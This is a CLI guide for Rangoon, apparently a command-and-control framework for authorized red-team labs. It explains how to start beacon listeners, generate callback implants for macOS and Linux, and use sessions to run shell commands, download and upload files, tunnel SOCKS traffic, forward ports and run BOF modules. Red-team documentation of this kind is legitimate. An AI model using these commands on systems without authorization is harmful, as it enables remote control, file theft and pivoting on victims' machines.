# Rangoon CLI guide

Use this guide when you want to operate from a terminal. It covers the server's
embedded console and the optional `rangoon-client`. No Node.js or Wails build is
needed for this path. Use Rangoon only on systems you own or are authorized to
test.

## 1. Get and verify the source

From a terminal:

```sh
git clone https://github.com/mug33nn/Rangoon.git
cd Rangoon
go mod download
go test ./cmd/... ./internal/...
```

Use a Go version that matches `go.mod`.

## 2. Start the server console

For a local lab, run this from the repository root:

```sh
go run ./cmd/rangoon-server
```

The server starts a default beacon listener on `127.0.0.1:8443`, an operator API
on `127.0.0.1:9443`, and an embedded `rangoon>` console. Keep this process open.

For a LAN lab, replace `YOUR_SERVER_IP` with an address reachable by your lab
agents:

```sh
go run ./cmd/rangoon-server \
  -addr 0.0.0.0:8443 \
  -listener-url https://YOUR_SERVER_IP:8443 \
  -tls-hosts localhost,127.0.0.1,YOUR_SERVER_IP \
  -rotate-tls
```

The `-addr` value controls the listener bind address; `-listener-url` is the URL
placed in generated agents. Never use `0.0.0.0` for that URL.

## 3. Optional: connect a separate CLI client

The embedded server console is sufficient for a single operator. To use a
separate terminal on the server machine, start the server as above and then run:

```sh
go run ./cmd/rangoon-client \
  -url https://127.0.0.1:9443 \
  -state server-state
```

The `-state` directory supplies the local API token and CA certificate. For a
CLI client on another machine, start the server with an operator password and
an API bind address reachable from that machine:

```sh
go run ./cmd/rangoon-server \
  -addr 0.0.0.0:8443 \
  -api-addr 0.0.0.0:9443 \
  -listener-url https://YOUR_SERVER_IP:8443 \
  -operator-password 'change-this-password' \
  -tls-hosts localhost,127.0.0.1,YOUR_SERVER_IP \
  -rotate-tls
```

Copy `server-state/server.crt` securely to the client machine. There, run
`rangoon-client` with a path to the copied certificate:

```sh
go run ./cmd/rangoon-client \
  -url https://YOUR_SERVER_IP:9443 \
  -ca /path/to/server.crt \
  -password 'change-this-password' \
  -name client-a
```

Commands below work at the `rangoon>` prompt in either CLI console.

## 4. Create a listener and generate an agent

The server starts a default listener unless you use `-no-listener`. To add a
named HTTPS listener from the console:

```text
rangoon> listener add lab-https --type=https-beacon --bind=0.0.0.0:8444 --url=https://YOUR_SERVER_IP:8444
rangoon> listeners
```

Choose an unused bind port if the default listener already uses `8443`.
`--bind` is the server address; `--url` must be reachable from the lab host.

Generate an agent for a supported lab target:

```text
rangoon> generate --listener=lab-https --os=darwin --arch=arm64 --sleep=30 --jitter=20
rangoon> generate --listener=lab-https --os=linux --arch=amd64 --sleep=30 --jitter=20
rangoon> generate --listener=lab-https --os=linux --arch=arm64 --sleep=30 --jitter=20
```

Generated payloads go to `out/`. Run one on your authorized lab host. If you
build full macOS payloads on Linux, see [Darwin cross-compilation](DARWIN_CROSS_COMPILE.md).

## 5. Use a session

```text
rangoon> sessions
rangoon> interact 1
beacon> help
beacon> info
beacon> whoami
beacon> pwd
beacon> ls
beacon> ps
beacon> env
beacon> sleep 30 20
beacon> back
```

`sleep 30 20` sets a 30-second sleep with 20% jitter. At the `beacon>` prompt,
`exec /bin/hostname` runs a program directly; `shell uname -a` runs a shell
command.

File commands in the selected Beacon session:

```text
beacon> read /etc/hosts
beacon> download /tmp/test.txt
beacon> upload /local/path/test.txt /tmp/test.txt
```

## 6. SOCKS, forwarding, and modules

At the `beacon>` prompt, `socks 1080` starts a SOCKS listener bound to
`127.0.0.1:1080` on the **server machine**, tunneling through the selected
session; `socks stop` stops it. The CLI does not provide the desktop UI's
`proxy>` terminal. Configure your own proxy client on the server machine if you
want local commands to use that listener. A remote CLI client's own
`127.0.0.1:1080` is a different address.

```text
beacon> socks 1080
beacon> rportfwd 9000 127.0.0.1 22
beacon> rportfwd stop 9000
beacon> socks stop
```

For BOF examples and build instructions, see [bof/README.md](../bof/README.md).
Direct BOF use is a Beacon command:

```text
beacon> bof /absolute/path/to/bof/macos/sample.o hello
```

Only run modules that match the session OS and architecture. For UI manifests
and playbooks, use the [desktop UI guide](UI.md).

To create a TCP link listener through an existing session, use
`beacon> link_tcp 9001`; stop it with `beacon> link_tcp stop 9001`. A
`tcp-beacon` payload can then connect to that parent session listener.

## Troubleshooting

- If an agent cannot connect, confirm the listener is running, its public URL
  is reachable from the lab host, and the firewall allows its port.
- If a remote CLI client reports a TLS certificate error, include the API URL's
  IP or DNS name in `-tls-hosts` and restart the server with `-rotate-tls`.
- Local state, payloads, downloads, and logs are generated data. Do not commit
  `server-state/`, `out/`, `downloads/`, or `logs/`.
